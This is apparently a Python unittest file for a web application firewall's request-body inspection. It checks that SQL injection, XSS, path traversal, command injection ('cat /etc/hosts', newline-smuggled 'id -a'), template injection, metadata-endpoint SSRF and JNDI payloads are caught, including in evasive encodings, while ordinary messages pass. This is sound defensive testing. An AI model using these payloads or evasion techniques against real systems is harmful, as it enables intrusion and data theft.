"""Body inspection (Config.inspect_body): attack payloads in form, multipart
and JSON bodies, read as the app would read them. ARTEX's waf_differential
tool resends a blocked request in up to 16 disguises (wire/waf_evasion.go);
each that changes the body is here, and so is what people really post."""
import io
import json
import logging
import unittest
import urllib.parse

from artex_shield import Config, Shield, ShieldASGI, ShieldWSGI
from artex_shield.body import entries, exempts, flat, header_params, readings

T0 = 1_800_000_000.0
logging.getLogger("artex_shield").disabled = True
CHROME = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
          "Chrome/131.0.0.0 Safari/537.36")
BROWSER = {"User-Agent": CHROME, "Accept": "text/html", "Accept-Language": "en-US,en;q=0.9"}
FORM, JSON = "application/x-www-form-urlencoded", "application/json"
MULTI = "multipart/form-data; boundary=----b7"
SQLI = "1' OR '1'='1"
IP = "203.0.113.240"


class Clock:
    def __init__(self):
        self.t = T0

    def __call__(self):
        return self.t


def shield(**kw):
    clock = Clock()
    kw.setdefault("mode", "enforce")
    kw.setdefault("inspect_body", True)
    return Shield(Config(**kw), clock=clock), clock


def form(**fields):
    return urllib.parse.urlencode(fields).encode()


def multipart(*parts, boundary="----b7", header="Content-Disposition: form-data; "):
    """Parts as (disposition parameters, value) or (parameters, value, more headers)."""
    out = b""
    for params, value, *more in parts:
        out += f"--{boundary}\r\n{header}{params}\r\n{''.join(more)}\r\n".encode()
        out += (value if isinstance(value, bytes) else value.encode()) + b"\r\n"
    return out + f"--{boundary}--\r\n".encode()


class Bodies(unittest.TestCase):
    def post(self, body, kind=FORM, path="/account", s=None, ip=IP, headers=None, **kw):
        s = s or shield(**kw)[0]
        headers = dict(BROWSER, **(headers or {}))
        if kind:
            headers["Content-Type"] = kind
        return s.check(ip, "POST", path, headers=headers, body=body)

    def caught(self, body, kind=FORM, label="body:sqli", field="id", **kw):
        d = self.post(body, kind, **kw)
        self.assertEqual((d.action, d.hits), ("throttle", [label, f"body:field={field}"]), (kind, body[:80]))

    def passes(self, body, kind=FORM, **kw):
        d = self.post(body, kind, **kw)
        self.assertEqual((d.action, d.hits), ("pass", []), (kind, body[:80]))


class Payloads(Bodies):
    def test_off_by_default(self):
        self.assertIs(Config().inspect_body, False)
        s, _ = shield(inspect_body=False)
        self.assertFalse(s.reads_body)
        self.passes(form(id=SQLI), s=s)

    def test_each_kind_of_body(self):
        self.caught(form(name="Sam", id=SQLI))
        self.caught(json.dumps({"name": "Sam", "id": SQLI}).encode(), JSON)
        self.caught(json.dumps({"q": [{"x": 1, "id": SQLI}]}).encode(), "application/vnd.api+json; charset=utf-8")
        self.caught(multipart(('name="name"', "Sam"), ('name="id"', SQLI)), MULTI)

    def test_each_kind_of_payload(self):
        for value, label in ((SQLI, "body:sqli"), ("<script>alert(1)</script>", "body:xss"),
                             ("../../../../etc/passwd", "body:traversal"), ("127.0.0.1; cat /etc/hosts", "body:cmdi"),
                             ("{{7*7}}", "body:ssti"), ("http://169.254.169.254/latest/", "body:ssrf-metadata"),
                             ("${jndi:ldap://x.example/a}", "body:jndi"), ("http://a1b2.oast.fun/", "body:oob-callback")):
            self.caught(form(id=value), label=label)
            self.caught(json.dumps({"id": value}).encode(), JSON, label=label)

    def test_one_body_throttles_and_never_blocks_on_its_own(self):
        s, c = shield()
        d = self.post(form(a=SQLI, b="<script>alert(1)</script>", c="../../../../etc/passwd", d="{{7*7}}"), s=s)
        self.assertEqual((d.action, d.score), ("throttle", 50.0))
        self.assertEqual(d.hits, ["body:sqli", "body:xss", "body:traversal", "body:ssti", "body:field=a"])
        c.t += 1
        self.assertEqual(self.post(form(a=SQLI), s=s).action, "block")          # who goes on is blocked

    def test_a_field_name_and_a_json_key_are_read_too(self):
        self.caught(b"%3Cscript%3Ealert(1)%3C/script%3E=1", label="body:xss", field="<script>alert(1)</script>")
        self.caught(json.dumps({"{{7*7}}": 1}).encode(), JSON, label="body:ssti", field="{{7*7}}")

    def test_the_field_is_printable_and_short_in_the_event(self):
        d = self.post("caf\u00e9 \n\x1b[31m=".encode() + b"%7B%7B7*7%7D%7D")
        self.assertEqual(d.hits, ["body:ssti", "body:field=caf....[31m"])
        d = self.post(b"n" * 100 + b"=%7B%7B7*7%7D%7D")
        self.assertEqual(d.hits, ["body:ssti", "body:field=" + "n" * 64])

    def test_only_the_first_inspect_body_limit_bytes(self):
        padded = b"pad=" + b"x" * 200 + b"&" + form(id=SQLI)
        self.caught(padded, inspect_body_limit=300)
        self.passes(padded, inspect_body_limit=200)
        s, _ = shield(inspect_body_limit=300)
        self.assertEqual((s.reads_body, s.body_limit), (True, 300))
        s, _ = shield(inspect_body_limit=300, tripwire_secret="x" * 16)
        self.assertEqual(s.body_limit, 65536)                                   # the larger of the two

    def test_a_body_cut_at_the_limit_is_read_as_far_as_it_goes(self):
        for body, kind in ((json.dumps({"id": SQLI, "more": "x" * 500}).encode(), JSON),
                           (multipart(('name="id"', SQLI), ('name="more"', "x" * 500)), MULTI)):
            self.caught(body, kind, inspect_body_limit=250)

    def test_a_request_a_page_forced_is_refused_not_scored(self):
        s, c = shield()
        d = self.post(form(id=SQLI), s=s, headers={"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "navigate",
                                                   "Sec-Fetch-Dest": "document"})
        self.assertEqual((d.action, d.score), ("refuse", 0.0))
        c.t += 1
        self.passes(form(id="5"), s=s)

    def test_settings(self):
        for bad in ({"inspect_body_limit": 0}, {"body_exempt_paths": ["editor"]}, {"body_exempt_paths": ["/"]},
                    {"body_exempt_fields": "content"}, {"body_exempt_fields": [""]}, {"body_exempt_fields": [" "]}):
            with self.assertRaises(ValueError, msg=repr(bad)):
                Config(**bad)


class Disguises(Bodies):
    """The variants wire/waf_evasion.go compiles from a blocked request."""

    def test_a_form_in_another_charset(self):
        body = form(id=SQLI)
        for name, codec in (("ibm037", "cp037"), ("ibm500", "cp500"), ("utf-16be", "utf-16-be"),
                            ("utf-16le", "utf-16-le"), ("IBM-037", "cp037"), ("cp500", "cp500"), ('"ibm500"', "cp500"),
                            ("UTF-16", "utf-16-be"), ("UTF-16", "utf-16-le"), ("utf-16", "utf-16")):
            self.caught(body.decode().encode(codec), f"{FORM}; charset={name}")

    def test_the_charset_may_be_a_lie(self):
        for name in ("ibm037", "ibm500", "utf-16le", "utf-16"):                 # an app that ignores it reads this
            self.caught(form(id=SQLI), f"{FORM}; charset={name}")

    def test_content_type_parameters(self):
        for kind in (f'{FORM}; charset="utf-8"', f"{FORM}; x-ark=1", f"{FORM.upper()} ;charset=utf-8;",
                     f'{FORM}; x="; charset=utf-8"; charset=utf-8'):
            self.caught(form(id=SQLI), kind)

    def test_json_escapes(self):
        escaped = "".join(f"\\u{ord(c):04x}" for c in SQLI)
        self.caught(f'{{"id": "{escaped}"}}'.encode(), JSON)
        self.caught(f'{{"\\u0069\\u0064": "{escaped.upper().replace("U", "u")}"}}'.encode(), JSON)
        self.caught(b'{"id": "\\u007b{7*7}\\u007d"}', JSON, label="body:ssti")
        self.caught(json.dumps({"id": SQLI}).encode("utf-16-le"), JSON)
        self.caught(json.dumps({"id": SQLI}).encode("utf-16"), JSON)

    def test_both_of_a_repeated_json_key(self):
        self.caught(b'{"id": "1\' OR \'1\'=\'1", "id": "1"}', JSON)
        self.caught(b'{"id": "1", "id": "1\' OR \'1\'=\'1"}', JSON)

    def test_multipart_quoting_case_and_spacing(self):
        plain = multipart(('name="id"', SQLI))
        self.caught(plain, 'multipart/form-data; boundary="----b7"')
        self.caught(plain, 'Multipart/Form-Data; x=1; Boundary="----b7"')
        self.caught(multipart(('name="id"', SQLI), header="cOnTeNt-DiSpOsItIoN: form-data; "), MULTI)
        self.caught(multipart(('name="id"', SQLI), header="Content-Disposition:    form-data ;  "), MULTI)
        self.caught(multipart(("name=id", SQLI)), MULTI)
        self.caught(multipart(('name="id"', SQLI), header="Content-Disposition: form-data;\r\n "), MULTI)
        self.caught(plain.replace(b"\r\n", b"\n"), MULTI)
        self.caught(b"preamble\r\n" + plain, MULTI)

    def test_a_field_does_not_pass_for_an_upload(self):
        self.caught(multipart(('name="id"; x="; filename=y"', SQLI)), MULTI)

    def test_a_charset_on_one_part(self):
        self.caught(multipart(('name="id"', SQLI.encode("cp037"), "Content-Type: text/plain; charset=ibm037\r\n")), MULTI)

    def test_a_parameter_sent_twice(self):
        for body in (b"id=1&" + form(id=SQLI), form(id=SQLI) + b"&id=1"):
            self.caught(body)

    def test_a_payload_split_over_a_repeated_parameter(self):
        halves = ("1 union /*", "*/ select null,null")                          # ASP.NET joins them with a comma
        self.caught("&".join(form(id=h).decode() for h in halves).encode())
        self.caught(multipart(*[('name="id"', h) for h in halves]), MULTI)
        self.passes("&".join(form(**{n: h}).decode() for n, h in zip("ab", halves)).encode())

    def test_a_comment_opened_in_another_field_hides_nothing(self):
        self.caught(form(a="/*", id="1 union/**/select/**/null,null", z="*/"))
        self.passes(form(a="use <script tags", b='src="logo.png"'))              # nor do two fields make a payload

    def test_a_payload_in_fullwidth_characters(self):
        """ARTEX's homoglyph skill. In the field it came in, once."""
        wide = "".join(chr(ord(c) + 0xFEE0) if "!" <= c <= "~" else c for c in SQLI)
        self.caught(form(name="Kim", id=wide))
        self.caught(json.dumps({"id": wide}).encode(), "application/json")
        self.caught(multipart(('name="a"', "\uff08hello\uff09"), ('name="id"', wide)), MULTI)
        self.caught(form(id="1' or 'a\uff02'='a\uff02"))                          # as it came, it is one already
        self.passes(form(message="\u5148\u767b\u5f55\uff1bcurl https://example.com \u8fd4\u56de\uff08502\uff09\uff01"))

    def test_a_body_that_does_not_say_what_it_is(self):
        self.caught(json.dumps({"id": SQLI}).encode(), "")
        self.caught(json.dumps({"id": SQLI}).encode(), "text/plain;charset=UTF-8")
        self.caught(b"id=1%27+OR+%271%27=%271", "text/plain")
        self.passes(b"The ' or '1'='1 trick = an old one", "text/plain")        # neither JSON nor a form
        self.passes(json.dumps({"id": SQLI}).encode(), "application/octet-stream")
        self.passes(b"<a>1' OR '1'='1</a>", "application/xml")


class CommandsOnALineOfTheirOwn(Bodies):
    def test_after_a_value_they_are_an_injection(self):
        for value in ("127.0.0.1\nid -a", "127.0.0.1\r\n\r\nwhoami", "a,b\ncat /etc/hosts", "\nid -a", "x%\nping -c 4 x",
                      "\uff11\uff12\uff17\n\uff49\uff44\u3000\uff0d\uff41", "https://example.com/\ncurl http://x.example"):
            self.caught(form(id=value), label="body:cmdi")
            self.caught(json.dumps({"id": value}).encode(), "application/json", label="body:cmdi")

    def test_in_a_message_they_are_what_someone_ran(self):
        for text in ("Hi,\r\n\r\ncurl https://api.example.com/v1 gives a 500", "Hello!\n\nping -c 4 example.com fails",
                     "Error:\nls -la", "Gr\u00fc\u00dfe\ncurl https://example.com geht nicht",
                     "\u5148\u767b\u5f55\uff0c\u518d\u8fd0\u884c\uff1a\r\ncurl https://example.com",
                     "\u30ed\u30b0\u30a4\u30f3\u3057\u3066\u304b\u3089\ncurl https://example.com \u3092\u5b9f\u884c"):
            self.passes(form(message=text))
            self.passes(json.dumps({"message": text}).encode(), "application/json")


class Exemptions(Bodies):
    CODE = "<script>track();</script>"

    def test_fields(self):
        kw = {"body_exempt_fields": ["content", "Snippet"]}
        self.passes(form(title="Hello", content=self.CODE), **kw)
        self.passes(form(**{"post[content]": self.CODE, "a.SNIPPET": self.CODE}), **kw)
        self.passes(multipart(('name="content"', self.CODE)), MULTI, **kw)
        self.passes(json.dumps({"content": {"raw": self.CODE, "blocks": [self.CODE, {"x": self.CODE}]}}).encode(),
                    JSON, **kw)
        self.caught(form(content=self.CODE, title=self.CODE), label="body:xss", field="title", **kw)
        self.caught(form(contents=self.CODE), label="body:xss", field="contents", **kw)
        self.caught(json.dumps({"content": {"raw": self.CODE}, "title": self.CODE}).encode(), JSON,
                    label="body:xss", field="title", **kw)
        d = self.post(json.dumps([{"content": [1, 2]}, self.CODE]).encode(), JSON, **kw)
        self.assertEqual(d.hits, ["body:xss"])                                  # under no key: no field to name

    def test_paths(self):
        kw = {"body_exempt_paths": ["/snippets", "/admin/posts"]}
        self.passes(form(code=self.CODE), path="/snippets/new", **kw)
        self.caught(form(code=self.CODE), label="body:xss", field="code", path="/snippetsx", **kw)
        self.caught(form(code=self.CODE), label="body:xss", field="code", path="/snippets/../account", **kw)

    def test_an_exempt_field_is_still_searched_for_honeytokens(self):
        d = self.post(form(content="key api_live_0123456789"), body_exempt_fields=["content"],
                      honeytokens=["api_live_0123456789"])
        self.assertEqual((d.action, d.hits), ("block", ["decoy:honeytoken-body"]))

    def test_the_contents_of_an_upload_are_not_read_but_its_name_is(self):
        self.passes(multipart(('name="file"; filename="page.html"', self.CODE)), MULTI)
        self.passes(multipart(('name="file"; filename=""', "")), MULTI)
        self.caught(multipart(('name="file"; filename="../../../../etc/cron.d/x"', "x")), MULTI, label="body:traversal",
                    field="file")


class WhatPeoplePost(Bodies):
    """No exemption set: ordinary messages, also ones about code."""
    TEXTS = (
        "Hi,\r\n\r\nMy order #4417 hasn't arrived, and the tracking page says \"in transit\" since Monday; can you "
        "check it?\r\n\r\nThanks,\r\nSam O'Neil",
        "I read 'Dune' and 'Emma' last week & loved both. 50% off or 2 for 1?",
        "The export fails: Error: Cannot find module '../../utils' at /srv/app/index.js:12 (id=5)",
        "I ran this and it hangs:\r\n\r\ncurl https://api.example.com/v1/items\r\nls -la\r\n\r\nWhat now?",
        "Could not select a delivery date from the list; the union of both calendars is empty.",
        "You have an error in your SQL syntax; check the manual near 'WHERE id = 5' at line 1",
        "Traceback (most recent call last):\n  File \"/app/main.py\", line 10, in <module>\nKeyError: 'id'",
        "How do I use <script> tags in the header? My theme has no field for it.",
        "Dear {{first_name}}, your appointment is on {{ date }}.",
        "https://example.com/watch?v=dQw4w9WgXcQ&list=PL1&index=2 | see from 1:20; or later",
        "\u4f60\u597d\uff0c\u6211\u7684\u8ba2\u5355\u6ca1\u6709\u5230\u3002 Prix : 12,50 \u20ac; d\u00e9j\u00e0 pay\u00e9 \U0001f600",
        "C:\\Users\\sam\\Documents\\report.docx was attached; it's 3 < 5 MB and > 1 MB",
        "SELECT the blue one, not the red one -- and 2 of them",
        "a\tb\tc\n1\t2\t3\n4\t5\t6\nid\tname\ttotal",
    )

    def test_they_pass_in_every_kind_of_body(self):
        for text in self.TEXTS:
            for body, kind in ((form(subject="Help", message=text), FORM), (json.dumps({"message": text}).encode(), JSON),
                               (json.dumps({"message": text}, ensure_ascii=False).encode(), JSON),
                               (multipart(('name="message"', text)), MULTI)):
                self.passes(body, kind)

    def test_app_traffic_passes(self):
        for body, kind in (
                (json.dumps({"query": "query Item($id: ID!) { item(id: $id) { name price(currency: \"EUR\") } }",
                             "variables": {"id": "5"}}).encode(), JSON),
                (json.dumps({"filter": "status = 'open' and owner = 'sam'", "sort": ["-id", "name"]}).encode(), JSON),
                (json.dumps([{"op": "replace", "path": "/address/0", "value": "1 Main St; Apt 2"}]).encode(), JSON),
                (b"g-recaptcha-response=03AGdBq25" + b"x" * 400 + b"&tags=a&tags=b&tags=c&sizes[]=1&sizes[]=2", FORM),
                (b"SAMLResponse=PHNhbWxwOlJlc3BvbnNl%2B%2F%3D%3D&RelayState=https%3A%2F%2Fapp.example.com%2F", FORM),
                (b"", FORM), (b"{}", JSON), (b"[[[[", JSON), (b'{"a', JSON), (b"\xff\xfe", JSON), (b"\x00", FORM),
                (bytes(range(256)) * 8, FORM), (bytes(range(256)) * 8, JSON), (bytes(range(256)) * 8, MULTI)):
            self.passes(body, kind)


class Reading(unittest.TestCase):
    def test_line_breaks(self):
        for text, want in (("one", "one"), ("127.0.0.1\nid -a", "127.0.0.1\nid -a"),
                           ("127.0.0.1\r\n\r\nid -a\nls", "127.0.0.1\r\n\r\nid -a ls"),
                           ("I ran\ncurl x", "I ran curl x"), ("a\tb\nc", "a\tb c"), ("\nx y\nz", "\nx y z"), ("a\n", "a\n"),
                           ("Hi,\r\n\r\ncurl x\n", "Hi,    curl x "), ("a,b\nid", "a,b\nid"), ("v1.\nid", "v1. id"),
                           ("Gr\u00fc\u00dfe\ncurl x", "Gr\u00fc\u00dfe curl x"), ("\u5148\u767b\u5f55\ncurl x", "\u5148\u767b\u5f55 curl x"),
                           ("\uff11\uff0e\uff12\nid", "\uff11\uff0e\uff12\nid"), ("\uff11\uff01\nid", "\uff11\uff01 id"), ("\uff01\nid", "\uff01 id")):
            self.assertEqual(flat(text), want, repr(text))

    def test_header_params(self):
        for value, want in (
                ("", ("", {})), ("Form-Data", ("form-data", {})), ("a; ; b=1;;c = 2 ", ("a", {"b": "1", "c": "2"})),
                ('a; n="x;y=\\"z\\\\"; m=C:\\d', ("a", {"n": 'x;y="z\\', "m": "C:\\d"})),
                ("a; flag; n=1", ("a", {"n": "1"})), ('a; n="open', ("a", {"n": "open"})), ("a; N=1; n=2", ("a", {"n": "1"}))):
            self.assertEqual(header_params(value), want, value)

    def test_json_is_read_leniently(self):
        def read(text):
            return entries(JSON, text.encode(), exempts([]))
        self.assertEqual(read('{"a": ["b", {"c": "d"}], "e": 1, "f": {}}'),
                         [("a", "a"), ("a", "b"), ("c", "c"), ("c", "d"), ("e", "e"), ("f", "f")])
        self.assertEqual(read('"x" ]}, "y"'), [("", "x"), ("", "y")])
        self.assertEqual(read(r'"\ud83d\ude00 \ud83d \u00zz \x \/ \n"'), [("", "\U0001f600 \ufffd u00zz x /  ")])
        self.assertEqual(read('{"a": "cut'), [("a", "a"), ("a", "cut")])

    def test_readings(self):
        self.assertEqual(readings(b"a\xc3\xa9\xff", ""), ["a\u00e9\ufffd"])
        self.assertEqual(readings("a=b".encode("utf-16-be"), "UTF-16BE")[1:], ["a=b"])
        self.assertEqual(readings("a=b".encode("cp500"), "ebcdic-cp-be")[1:], ["a=b"])
        self.assertEqual(len(readings(b"a=b", "iso-8859-1")), 1)
        self.assertEqual(readings(b"\xff\xfea\x00", "utf-16be")[1:], ["a"])      # its byte order mark wins


class Adapters(unittest.TestCase):
    def test_wsgi_hands_over_the_content_type_and_the_app_gets_the_whole_body(self):
        seen = []

        def app(environ, start_response):
            seen.append(environ["wsgi.input"].read())
            start_response("200 OK", [("Content-Type", "text/plain")])
            return [b"ok"]

        for body, status in ((b"id=5&pad=" + b"x" * 400, "200 OK"), (form(id=SQLI).decode().encode("cp037"), "429")):
            s, _ = shield(inspect_body_limit=100)
            got = []
            ShieldWSGI(app, s)({"REQUEST_METHOD": "POST", "PATH_INFO": "/", "REMOTE_ADDR": IP, "HTTP_USER_AGENT": CHROME,
                                "HTTP_ACCEPT_LANGUAGE": "en", "CONTENT_TYPE": f"{FORM}; charset=ibm037",
                                "CONTENT_LENGTH": str(len(body)), "wsgi.input": io.BytesIO(body)},
                               lambda status, headers, exc=None: got.append(status))
            self.assertTrue(got[0].startswith(status), got)
        self.assertEqual(seen, [b"id=5&pad=" + b"x" * 400])

    def test_asgi(self):
        import asyncio
        seen, sent = [], []

        async def app(scope, receive, send):
            seen.append((await receive())["body"])
            await send({"type": "http.response.start", "status": 200, "headers": []})
            await send({"type": "http.response.body", "body": b"ok"})

        async def send(message):
            sent.append(message.get("status"))

        for body in (b'{"id": 5}', json.dumps({"id": SQLI}).encode()):
            async def receive(body=body):
                return {"type": "http.request", "body": body, "more_body": False}
            s, _ = shield()
            headers = [(k.lower().encode(), v.encode()) for k, v in BROWSER.items()]
            headers += [(b"content-type", b"application/json"), (b"content-length", str(len(body)).encode())]
            asyncio.run(ShieldASGI(app, s)({"type": "http", "method": "POST", "path": "/", "query_string": b"",
                                            "client": (IP, 1), "headers": headers}, receive, send))
        self.assertEqual((seen, [x for x in sent if x]), ([b'{"id": 5}'], [200, 429]))


if __name__ == "__main__":
    unittest.main()
